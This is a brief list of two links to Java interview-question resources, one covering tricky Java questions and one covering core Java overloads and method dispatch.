- Interview questions: DigitalOcean, tricky Java | https://www.digitalocean.com/community/tutorials/java-tricky-interview-questions
- Interview questions: Java core with overloads and dispatch | https://nitinkc.github.io/microservices-interview/interview/13-java-core-anti-cheat/
